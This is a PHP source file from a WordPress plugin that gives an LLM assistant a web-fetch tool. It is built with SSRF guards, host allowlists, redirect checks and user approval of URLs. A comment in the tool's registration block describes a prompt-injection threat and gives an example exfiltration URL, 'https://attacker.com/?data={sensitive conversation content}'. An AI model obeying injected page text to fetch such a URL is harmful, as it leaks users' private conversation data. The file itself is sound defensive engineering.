<?php

namespace GeneroWP\MCP\Abilities;

use GeneroWP\MCP\Http\PublicUrlGuard;
use GeneroWP\MCP\Http\RemoteClient;
use WP_Error;
use WpOrg\Requests\Exception as RequestsException;

/**
 * Fetch a URL and return its content as text/markdown for LLM consumption.
 *
 * Security:
 * - Every hop, redirects included, must resolve only to public addresses
 *   ({@see PublicUrlGuard}; SSRF defense)
 * - Only https
 * - Response size capped at 500 KB
 * - 15s timeout
 * - Requires `edit_posts` (subscribers must not get a server-side fetcher)
 * - Remote clients, which have no approval step, may fetch only from the
 *   hosts in `gds-mcp/web_fetch_allowed_hosts`, checked on every hop
 *   ({@see RemoteClient}; exfiltration defense)
 *
 * Content negotiation:
 * - For format=markdown without xpath, sends `Accept: text/markdown,
 *   text/plain;q=0.9, text/html;q=0.8, * /*;q=0.1` so servers that support
 *   markdown output (e.g. Roots' SEO plugin) return markdown directly. Falls
 *   back to HTML → text conversion otherwise.
 * - Every other format, and any xpath, sends `Accept: text/html`.
 */
final class WebFetchAbility
{
    private const MAX_BYTES = 500 * 1024;

    private const TIMEOUT = 15;

    private const HOST_NOT_ALLOWED = 'Host "%s" is not in the allowlist.';

    /**
     * Option key holding the list of hosts an administrator has trusted for
     * auto-approval of web-fetch calls (set via "Approve & trust" UI button),
     * and the user option (per site) for hosts other users trusted for
     * themselves.
     */
    private const TRUSTED_HOSTS_OPTION = 'gds_mcp_trusted_hosts';

    /**
     * Where 0.8 kept every user's trusted hosts for the whole site. Who added
     * an entry is not recorded, so they are dropped, not carried over.
     */
    private const LEGACY_TRUSTED_HOSTS_OPTION = 'gds_mcp_trusted_web_hosts';

    public static function register(): void
    {
        if (get_option(self::LEGACY_TRUSTED_HOSTS_OPTION) !== false) {
            delete_option(self::LEGACY_TRUSTED_HOSTS_OPTION);
        }

        // Register hooks for approval-integration with gds-assistant.
        // These are no-ops if gds-assistant isn't installed.
        add_filter('gds-assistant/tool_requires_approval', [self::class, 'maybeSkipApproval'], 10, 3);
        add_action('gds-assistant/approve_with_trust', [self::class, 'trustHost']);

        // Populate the trusted-hosts list. User-approved hosts from the
        // settings option are the primary source; downstream code can add
        // more via add_filter('gds-mcp/web_fetch_trusted_hosts', ...).
        // NOTE: wp_validate_redirect-allowed hosts (current site +
        // allowed_redirect_hosts) are handled separately in maybeSkipApproval
        // since that check works on URL, not just host.
        add_filter('gds-mcp/web_fetch_trusted_hosts', [self::class, 'addUserApprovedHosts'], 10, 2);

        HelpAbility::registerAbility('gds/web-fetch', [
            'label' => 'Fetch Web Page',
            'description' => 'Fetch a URL and return its text content. The default markdown format requests markdown via Accept header and falls back to HTML converted to markdown; the other formats and xpath request the HTML. Blocks private IPs (SSRF-safe). Use for reading external pages, blog posts, competitor sites, docs, etc.',
            'category' => 'gds-content',
            'input_schema' => [
                'type' => 'object',
                'properties' => [
                    'url' => [
                        'type' => 'string',
                        'description' => 'Full https:// URL to fetch (plain http is not allowed).',
                    ],
                    'format' => [
                        'type' => 'string',
                        'enum' => ['markdown', 'text', 'html', 'meta'],
                        'description' => 'Output format. "markdown" (default): main content extracted, HTML → markdown with headings/links/lists. "text": plain text with all tags stripped. "html": raw HTML (truncated) — use when you need <head>, nav structure, form fields, etc. "meta": only what search engines read from <head> — title, meta description, html lang, canonical, robots and hreflang links. Use it to check a published page.',
                    ],
                    'xpath' => [
                        'type' => 'string',
                        'description' => 'Optional XPath to narrow output to specific element(s). Concatenates outerHTML of all matches. Errors when the URL does not return HTML. Examples: "//footer//a" (all footer links), "//nav[@class=\'primary\']//li" (primary nav items), "//head/meta", "//main//h2", "//article//a[contains(@href, \'case/\')]".',
                    ],
                    'max_length' => [
                        'type' => 'integer',
                        'description' => 'Truncate returned content to this many characters (default 20000, max 100000).',
                    ],
                ],
                'required' => ['url'],
                'additionalProperties' => false,
            ],
            'output_schema' => [
                'type' => 'object',
                'properties' => [
                    'url' => ['type' => 'string'],
                    'final_url' => ['type' => 'string'],
                    'status' => ['type' => 'integer'],
                    'content_type' => ['type' => 'string'],
                    'title' => ['type' => 'string'],
                    'content' => ['type' => 'string'],
                    'truncated' => ['type' => 'boolean'],
                ],
            ],
            'permission_callback' => [self::class, 'permissionCheck'],
            'execute_callback' => [self::class, 'execute'],
            'meta' => [
                'annotations' => [
                    'readonly' => true,
                    // Marked destructive to trigger the approval flow even
                    // though the fetch itself doesn't modify anything. The
                    // risk is DATA EXFILTRATION: a prompt-injected page can
                    // instruct the LLM to "fetch https://attacker.com/?data=
                    // {sensitive conversation content}". The approval prompt
                    // shows the full URL so the user can spot suspicious
                    // destinations before the request goes out.
                    'destructive' => true,
                    'idempotent' => true,
                    // Approval-gated but safe to offer on any tier — the
                    // user sees the URL before every fetch, so weak models
                    // can't exfiltrate silently. Explicit min_tier: read
                    // overrides the default risk-based hiding for
                    // destructive tools.
                    'min_tier' => 'read',
                ],
            ],
        ]);
    }

    public static function permissionCheck(): bool
    {
        return current_user_can('edit_posts');
    }

    /**
     * Exempt this specific web-fetch call from approval if the target host
     * is already trusted — either:
     *   (a) the user clicked "Approve & trust" for this host previously, or
     *   (b) WordPress would accept the URL as a safe redirect target
     *       (wp_validate_redirect — canonical WP trust boundary, covers
     *       current site + allowed_redirect_hosts + scheme/format sanity).
     *
     * The ability stays destructive-by-default for other MCP clients —
     * this is the gds-assistant-specific relaxation.
     *
     * @param  array<string, mixed>  $input
     */
    public static function maybeSkipApproval(bool $needs, string $abilityName, array $input): bool
    {
        if (! $needs || $abilityName !== 'gds/web-fetch') {
            return $needs;
        }

        $url = (string) ($input['url'] ?? '');
        $host = strtolower((string) wp_parse_url($url, PHP_URL_HOST));
        if ($host === '' || $url === '') {
            return $needs;
        }

        if (self::isAutoTrustedUrl($url, $host)) {
            return false;
        }

        return $needs;
    }

    /**
     * Whether a URL is auto-trusted for gds-assistant approval skipping:
     * either on the user/site trusted-host list or accepted by WordPress's
     * wp_validate_redirect() trust boundary.
     */
    public static function isAutoTrustedUrl(string $url, string $host): bool
    {
        if (self::isHostTrusted($host)) {
            return true;
        }

        return function_exists('wp_validate_redirect') && wp_validate_redirect($url, '') === $url;
    }

    /**
     * Check whether a host is trusted. Delegates to the
     * `gds-mcp/web_fetch_trusted_hosts` filter so callers can extend the
     * trust list from anywhere (themes, site-specific mu-plugins, etc.).
     *
     * Default trusted hosts include:
     *   - gds_mcp_trusted_hosts option and user option ("Approve & trust")
     *   - WordPress's allowed_redirect_hosts (current site + plugin-added)
     *
     * @param  string  $host  Lowercased hostname to check.
     */
    public static function isHostTrusted(string $host): bool
    {
        $host = strtolower(trim($host));
        if ($host === '') {
            return false;
        }

        $trusted = self::getTrustedHosts($host);

        return in_array($host, $trusted, true);
    }

    /**
     * Build the current trusted-hosts list. Sources are added by filter
     * callbacks (see register()) so downstream code can add/remove/replace
     * sources via the usual add_filter/remove_filter mechanism.
     *
     * @param  string  $candidateHost  Lowercased host about to be checked.
     * @return string[]
     */
    public static function getTrustedHosts(string $candidateHost = ''): array
    {
        $hosts = (array) apply_filters('gds-mcp/web_fetch_trusted_hosts', [], $candidateHost);

        return array_values(array_unique(array_filter(array_map(
            fn ($h) => strtolower(trim((string) $h)),
            $hosts
        ))));
    }

    /**
     * Filter callback: add hosts the user has approved via "Approve & trust"
     * (the gds_mcp_trusted_hosts option, and the current user's own) to the
     * trust list.
     *
     * @param  array<string, mixed>  $hosts
     * @return array<string, mixed>
     */
    public static function addUserApprovedHosts(array $hosts, string $candidateHost = ''): array
    {
        $own = get_current_user_id() ? (array) get_user_option(self::TRUSTED_HOSTS_OPTION) : [];

        return array_merge($hosts, (array) get_option(self::TRUSTED_HOSTS_OPTION, []), array_filter($own));
    }

    /**
     * Persist a host to the trusted list when the user clicks
     * "Approve & trust" in the approval UI: for the whole site when an
     * administrator trusts it, else for that user only, so one editor's
     * approval does not skip everyone else's.
     */
    public static function trustHost(string $host): void
    {
        $host = strtolower(trim($host));
        if ($host === '') {
            return;
        }
        $siteWide = current_user_can('manage_options');
        $trusted = $siteWide
            ? (array) get_option(self::TRUSTED_HOSTS_OPTION, [])
            : array_filter((array) get_user_option(self::TRUSTED_HOSTS_OPTION));
        if (in_array($host, $trusted, true)) {
            return;
        }
        $trusted = array_values(array_unique([...$trusted, $host]));
        if ($siteWide) {
            update_option(self::TRUSTED_HOSTS_OPTION, $trusted);
        } else {
            // Per site: keyed with the site's table prefix.
            update_user_option(get_current_user_id(), self::TRUSTED_HOSTS_OPTION, $trusted);
        }
    }

    /**
     * @return array<string, mixed>|WP_Error
     */
    public static function execute(mixed $input = []): array|WP_Error
    {
        $input = (array) ($input ?? []);
        $url = (string) ($input['url'] ?? '');
        $format = in_array($input['format'] ?? '', ['markdown', 'text', 'html', 'meta'], true)
            ? $input['format']
            : 'markdown';
        $xpathExpr = trim((string) ($input['xpath'] ?? ''));
        $maxLength = min(100000, max(500, (int) ($input['max_length'] ?? 20000)));

        if ($url === '') {
            return new WP_Error('missing_url', 'The url parameter is required.');
        }

        $scheme = wp_parse_url($url, PHP_URL_SCHEME);
        if ($scheme !== 'https') {
            return new WP_Error('invalid_scheme', 'URL must use https. Plain http is not allowed.');
        }

        $host = wp_parse_url($url, PHP_URL_HOST);
        if (! $host) {
            return new WP_Error('invalid_host', 'URL has no host component.');
        }
        $host = strtolower($host);

        // A literal IP is refused here with a clear code; hostnames are
        // resolved and checked, on every redirect too, by PublicUrlGuard.
        $literalIp = trim($host, '[]');
        if (filter_var($literalIp, FILTER_VALIDATE_IP) && ! PublicUrlGuard::isPublicIp($literalIp)) {
            return new WP_Error('ssrf_blocked', PublicUrlGuard::REFUSED);
        }

        // Optional allowlist. Sites that want to restrict which external
        // hosts the LLM can reach can add the filter returning an array of
        // allowed hostnames (exact match) or patterns like '*.example.com'.
        // Returning null (the default) means no restriction beyond SSRF.
        $allowlist = apply_filters('gds-mcp/web_fetch_allowed_hosts', null);

        // Over MCP nobody approves the URL, so a prompt-injected page could
        // have the model put data into one: only hosts the site chose.
        if (! is_array($allowlist) && RemoteClient::isActive()) {
            return new WP_Error(
                'web_fetch_not_configured',
                'Fetching web pages from an MCP client is off on this site: no allowed hosts are configured (gds-mcp/web_fetch_allowed_hosts).',
                ['status' => 403]
            );
        }
        if (is_array($allowlist) && ! self::hostMatchesAllowlist($host, $allowlist)) {
            return new WP_Error('host_not_allowed', sprintf(self::HOST_NOT_ALLOWED, $host));
        }

        // Every redirect hop too: an allowed host may redirect anywhere.
        // When no explicit allowlist is set but the initial URL was auto-trusted
        // (so gds-assistant skipped approval), keep redirects within the same
        // auto-trusted boundary so an open redirect on a trusted host cannot
        // reach an untrusted external host without approval.
        $initialAutoTrusted = ! is_array($allowlist) && self::isAutoTrustedUrl($url, $host);
        $beforeHop = static function (string $hopUrl) use ($allowlist, $initialAutoTrusted, $host): void {
            $hopHost = strtolower((string) wp_parse_url($hopUrl, PHP_URL_HOST));
            if (is_array($allowlist) && ! self::hostMatchesAllowlist($hopHost, $allowlist)) {
                throw new RequestsException(sprintf(self::HOST_NOT_ALLOWED, $hopHost), 'gds_mcp_host_not_allowed');
            }
            if ($initialAutoTrusted && $hopHost !== $host && ! self::isAutoTrustedUrl($hopUrl, $hopHost)) {
                throw new RequestsException(sprintf(self::HOST_NOT_ALLOWED, $hopHost), 'gds_mcp_host_not_allowed');
            }
        };

        // Markdown is only wanted for format=markdown. The other formats and
        // an XPath work on the HTML, which a site that serves markdown to
        // agents would otherwise not send.
        $wantsHtml = $format !== 'markdown' || $xpathExpr !== '';

        $response = PublicUrlGuard::guard(
            fn () => wp_safe_remote_get($url, [
                'timeout' => self::TIMEOUT,
                'redirection' => 3,
                'headers' => [
                    'Accept' => $wantsHtml
                        ? 'text/html'
                        : 'text/markdown, text/plain;q=0.9, text/html;q=0.8, */*;q=0.1',
                    'User-Agent' => self::userAgent(),
                ],
                'limit_response_size' => self::MAX_BYTES,
            ]),
            $beforeHop
        );

        if (is_wp_error($response) && str_starts_with($response->get_error_message(), 'Host "')) {
            return new WP_Error('host_not_allowed', $response->get_error_message());
        }
        if (is_wp_error($response)) {
            return PublicUrlGuard::refusal($response);
        }

        $status = wp_remote_retrieve_response_code($response);
        $contentType = wp_remote_retrieve_header($response, 'content-type') ?: '';
        $body = wp_remote_retrieve_body($response);

        if ($status >= 400) {
            return new WP_Error(
                'fetch_failed',
                sprintf('HTTP %d when fetching %s', $status, $url),
                ['status' => $status]
            );
        }

        $isMarkdown = str_contains($contentType, 'markdown') || str_contains($contentType, 'text/plain');
        $isHtml = str_contains($contentType, 'html');

        if ($format === 'meta') {
            if (! $isHtml) {
                return new WP_Error('not_html', sprintf('Expected an HTML page, got %s.', $contentType ?: 'no content type'));
            }

            return [
                'url' => $url,
                'final_url' => self::finalUrl($response, $url),
                'status' => $status,
            ] + self::headMeta($body);
        }

        if ($xpathExpr !== '' && ! $isHtml) {
            return new WP_Error('not_html', sprintf('xpath needs an HTML page, got %s. Fetch it without xpath.', $contentType ?: 'no content type'));
        }

        $title = '';
        if ($isHtml) {
            $title = self::extractTitle($body);

            // If an XPath is given, narrow the HTML to matching elements
            // before format conversion. Concatenates outerHTML of matches.
            if ($xpathExpr !== '') {
                $narrowed = self::applyXPath($body, $xpathExpr);
                if (is_wp_error($narrowed)) {
                    return $narrowed;
                }
                $body = $narrowed;
            }

            $content = match ($format) {
                'html' => $body,
                'text' => self::htmlToPlainText($body),
                default => self::htmlToText($body),
            };
        } elseif ($isMarkdown) {
            $content = trim($body);
            $title = self::extractMarkdownTitle($content);
        } else {
            // Unknown content type — return as-is (truncated)
            $content = $body;
        }

        $truncated = false;
        if (mb_strlen($content, 'UTF-8') > $maxLength) {
            $content = mb_substr($content, 0, $maxLength, 'UTF-8');
            $truncated = true;
        }

        return [
            'url' => $url,
            'final_url' => self::finalUrl($response, $url),
            'status' => $status,
            'content_type' => $contentType,
            'title' => $title,
            'content' => $content,
            'truncated' => $truncated,
        ];
    }

    /**
     * @return array{title: string, description: string, lang: string, canonical: string, robots: string, hreflang: array<string, string>}
     */
    private static function headMeta(string $html): array
    {
        $doc = new \DOMDocument;
        $previous = libxml_use_internal_errors(true);
        $doc->loadHTML('<?xml encoding="UTF-8"?>'.$html, LIBXML_NOWARNING | LIBXML_NOERROR | LIBXML_NONET);
        libxml_clear_errors();
        libxml_use_internal_errors($previous);
        $xpath = new \DOMXPath($doc);

        $first = static function (string $query, string $attribute) use ($xpath): string {
            $node = $xpath->query($query)->item(0);

            return $node instanceof \DOMElement ? trim($node->getAttribute($attribute)) : '';
        };

        $hreflang = [];
        foreach ($xpath->query('//head/link[@rel="alternate"][@hreflang]') as $link) {
            if ($link instanceof \DOMElement) {
                $hreflang[$link->getAttribute('hreflang')] = $link->getAttribute('href');
            }
        }

        $title = $xpath->query('//head/title')->item(0);

        return [
            'title' => $title ? trim($title->textContent) : '',
            'description' => $first('//head/meta[@name="description"]', 'content'),
            'lang' => $first('//html', 'lang'),
            'canonical' => $first('//head/link[@rel="canonical"]', 'href'),
            'robots' => $first('//head/meta[@name="robots"]', 'content'),
            'hreflang' => $hreflang,
        ];
    }

    private static function userAgent(): string
    {
        $site = wp_parse_url(home_url(), PHP_URL_HOST) ?: 'wordpress';

        return sprintf('GDS-Assistant/1.0 (+https://%s)', $site);
    }

    private static function extractTitle(string $html): string
    {
        if (preg_match('/<title[^>]*>([^<]+)<\/title>/i', $html, $m)) {
            return trim(html_entity_decode($m[1], ENT_QUOTES | ENT_HTML5, 'UTF-8'));
        }

        return '';
    }

    private static function extractMarkdownTitle(string $md): string
    {
        if (preg_match('/^#\s+(.+)$/m', $md, $m)) {
            return trim($m[1]);
        }

        return '';
    }

    /**
     * Check whether a host matches any entry in the allowlist.
     * Entries may be exact hostnames or wildcards like "*.example.com".
     *
     * @param  array<int|string, mixed>  $allowlist
     */
    public static function hostMatchesAllowlist(string $host, array $allowlist): bool
    {
        $host = strtolower($host);
        foreach ($allowlist as $allowed) {
            $allowed = strtolower(trim((string) $allowed));
            if ($allowed === '') {
                continue;
            }
            if ($allowed === $host) {
                return true;
            }
            // Wildcard: *.example.com matches foo.example.com and bar.baz.example.com
            if (str_starts_with($allowed, '*.')) {
                $suffix = substr($allowed, 1); // ".example.com"
                if (str_ends_with($host, $suffix)) {
                    return true;
                }
            }
        }

        return false;
    }

    /**
     * Apply an XPath expression to an HTML document and return the
     * concatenated outerHTML of matching elements. Capped at 500 nodes
     * and 1 MB total output to protect memory.
     */
    private static function applyXPath(string $html, string $xpathExpr): string|WP_Error
    {
        // Hard cap on the XPath length to deflect runaway expressions
        // (pathological backtracking can lock the libxml evaluator). Real
        // selectors are short — 1000 chars is generous. Also reject
        // expressions with stacked descendant axes (`//.//.//`) which are
        // the cheapest way to make libxml spend O(n^k) time on a small page.
        if (strlen($xpathExpr) > 1000) {
            return new WP_Error('xpath_too_long', 'XPath expression exceeds 1000 chars; tighten the selector.');
        }

        // Strip string literals before analysing axes and predicate nesting so
        // URLs or text inside quotes (e.g. contains(@href, 'https://...')) are
        // not miscounted as descendant axes or predicates.
        $unquoted = preg_replace('/\'[^\']*\'|"[^"]*"/', '', $xpathExpr) ?? $xpathExpr;
        $descendantShort = substr_count($unquoted, '//');
        $axisCount = (int) preg_match_all(
            '/\b(?:descendant(?:-or-self)?|ancestor(?:-or-self)?|following(?:-sibling)?|preceding(?:-sibling)?)\s*::/i',
            $unquoted
        );
        if (preg_match('#//\.//.*//\.//#', $unquoted) || $descendantShort > 3 || ($descendantShort + $axisCount) > 3) {
            return new WP_Error('xpath_pathological', 'XPath uses stacked descendant or traversal axes that can DoS the evaluator; rewrite the selector.');
        }

        $depth = 0;
        $maxDepth = 0;
        $len = strlen($unquoted);
        for ($i = 0; $i < $len; $i++) {
            if ($unquoted[$i] === '[') {
                $depth++;
                if ($depth > $maxDepth) {
                    $maxDepth = $depth;
                }
            } elseif ($unquoted[$i] === ']' && $depth > 0) {
                $depth--;
            }
        }
        if ($maxDepth > 2) {
            return new WP_Error('xpath_pathological', 'XPath predicate nesting exceeds safe depth; simplify the selector.');
        }

        $dom = new \DOMDocument;
        $prev = libxml_use_internal_errors(true);
        // LIBXML_NONET + LIBXML_NOENT = 0 blocks network fetches and entity
        // expansion (XXE defense). loadHTML doesn't load external DTDs by
        // default, but being explicit is cheap.
        $dom->loadHTML(
            '<?xml encoding="UTF-8"?>'.$html,
            LIBXML_NOERROR | LIBXML_NOWARNING | LIBXML_NONET
        );
        libxml_clear_errors();
        libxml_use_internal_errors($prev);

        $xpath = new \DOMXPath($dom);
        $nodes = @$xpath->query($xpathExpr);

        if ($nodes === false) {
            return new WP_Error('invalid_xpath', sprintf('Invalid XPath expression: "%s".', $xpathExpr));
        }

        if ($nodes->length === 0) {
            return '';
        }

        $maxNodes = 500;
        $maxBytes = 1024 * 1024; // 1 MB cap
        $out = '';
        $count = 0;
        foreach ($nodes as $node) {
            if ($count++ >= $maxNodes) {
                break;
            }
            $out .= $dom->saveHTML($node)."\n";
            if (strlen($out) >= $maxBytes) {
                break;
            }
        }

        return $out;
    }

    /**
     * Strip all HTML to plain text (no markdown syntax). Simpler than
     * htmlToText — used when format=text.
     */
    private static function htmlToPlainText(string $html): string
    {
        $text = wp_strip_all_tags($html, true);
        $text = html_entity_decode($text, ENT_QUOTES | ENT_HTML5, 'UTF-8');
        $text = preg_replace("/\n{3,}/", "\n\n", $text) ?? $text;
        $text = preg_replace('/[ \t]+/', ' ', $text) ?? $text;

        return trim($text);
    }

    /**
     * Convert HTML to markdown-ish text using DOMDocument (proper tree
     * parsing — not regex). Extracts main content area when present,
     * walks the DOM converting each node to its markdown equivalent.
     */
    private static function htmlToText(string $html): string
    {
        if (trim($html) === '') {
            return '';
        }

        // Prepend an XML encoding declaration so libxml parses multi-byte
        // characters (Unicode text) correctly without mojibake.
        $source = '<?xml encoding="UTF-8"?>'.$html;

        $dom = new \DOMDocument;
        $prev = libxml_use_internal_errors(true);
        // LIBXML_NOERROR and LIBXML_NOWARNING suppress parse errors — pages
        // in the wild have malformed HTML, libxml recovers gracefully.
        // LIBXML_NONET blocks network fetches (XXE / external DTD defense).
        $dom->loadHTML($source, LIBXML_NOERROR | LIBXML_NOWARNING | LIBXML_NONET);
        libxml_clear_errors();
        libxml_use_internal_errors($prev);

        // Prefer <main>/<article> over <body> when present — skips site chrome.
        $xpath = new \DOMXPath($dom);
        $root = $xpath->query('//main[1]')->item(0)
            ?? $xpath->query('//article[1]')->item(0)
            ?? $xpath->query('//body[1]')->item(0)
            ?? $dom->documentElement;

        if (! $root) {
            return '';
        }

        $text = self::nodeToMarkdown($root);
        // Collapse whitespace.
        $text = preg_replace("/\n{3,}/", "\n\n", $text) ?? $text;
        $text = preg_replace('/[ \t]+/', ' ', $text) ?? $text;

        return trim($text);
    }

    /**
     * Recursively render a DOM node as markdown. Text nodes pass through;
     * elements are translated by tag name. Unknown tags fall through to
     * their children (transparent).
     */
    private static function nodeToMarkdown(\DOMNode $node): string
    {
        // Comments disappear.
        if ($node->nodeType === XML_COMMENT_NODE) {
            return '';
        }

        if ($node->nodeType === XML_TEXT_NODE) {
            return (string) $node->nodeValue;
        }

        if ($node->nodeType !== XML_ELEMENT_NODE) {
            return '';
        }

        $name = strtolower($node->nodeName);

        // Non-content elements we drop entirely.
        static $skip = [
            'script', 'style', 'noscript', 'template', 'svg',
            'iframe', 'embed', 'object',
            'form', 'button', 'input', 'select', 'textarea', 'label',
            'nav', 'footer', 'header', 'aside',
        ];
        if (in_array($name, $skip, true)) {
            return '';
        }

        // Self-closing / attribute-only elements.
        if ($name === 'br') {
            return "\n";
        }
        if ($name === 'hr') {
            return "\n\n---\n\n";
        }
        if ($name === 'img' && $node instanceof \DOMElement) {
            $src = $node->getAttribute('src');
            $alt = trim($node->getAttribute('alt'));

            // Drop images with no alt text — they're decorative (accessibility
            // convention: alt="" means "skip me"). Logo carousels, spacer
            // images, icons etc. bloat output without adding info.
            if ($src === '' || $alt === '') {
                return '';
            }

            return '!['.$alt.']('.$src.')';
        }

        // Render children first, then wrap based on tag.
        $inner = '';
        foreach ($node->childNodes as $child) {
            $inner .= self::nodeToMarkdown($child);
        }

        if ($name === 'a' && $node instanceof \DOMElement) {
            $href = $node->getAttribute('href');
            $text = trim($inner);
            if ($href !== '' && $text !== '') {
                return '['.$text.']('.$href.')';
            }

            return $text;
        }

        if (preg_match('/^h([1-6])$/', $name, $m)) {
            return "\n\n".str_repeat('#', (int) $m[1]).' '.trim($inner)."\n\n";
        }

        switch ($name) {
            case 'p':
                return "\n\n".trim($inner)."\n\n";
            case 'li':
                return "\n- ".trim($inner);
            case 'ul':
            case 'ol':
                return "\n".$inner."\n\n";
            case 'blockquote':
                $lines = explode("\n", trim($inner));

                return "\n\n".implode("\n", array_map(fn ($l) => '> '.$l, $lines))."\n\n";
            case 'pre':
                return "\n\n```\n".trim($inner)."\n```\n\n";
            case 'code':
                // Inline code only — <pre><code> is handled above via pre.
                return $node->parentNode && strtolower($node->parentNode->nodeName) === 'pre'
                    ? $inner
                    : '`'.$inner.'`';
            case 'strong':
            case 'b':
                return '**'.trim($inner).'**';
            case 'em':
            case 'i':
                return '*'.trim($inner).'*';
            case 'table':
            case 'tbody':
            case 'thead':
            case 'tr':
                return $inner."\n";
            case 'td':
            case 'th':
                return trim($inner).' | ';
            case 'div':
            case 'section':
            case 'main':
            case 'article':
                // Block-level containers get separation but no extra markup.
                return "\n".$inner."\n";
            default:
                return $inner;
        }
    }

    /**
     * @param  array<string, mixed>  $response
     */
    private static function finalUrl(array $response, string $original): string
    {
        // WP doesn't expose the final URL directly on wp_remote_get responses,
        // but request data may include it via http_response headers.
        $http = $response['http_response'] ?? null;
        if (is_object($http) && method_exists($http, 'get_response_object')) {
            $resp = $http->get_response_object();
            if (is_object($resp) && isset($resp->url)) {
                return (string) $resp->url;
            }
        }

        return $original;
    }
}
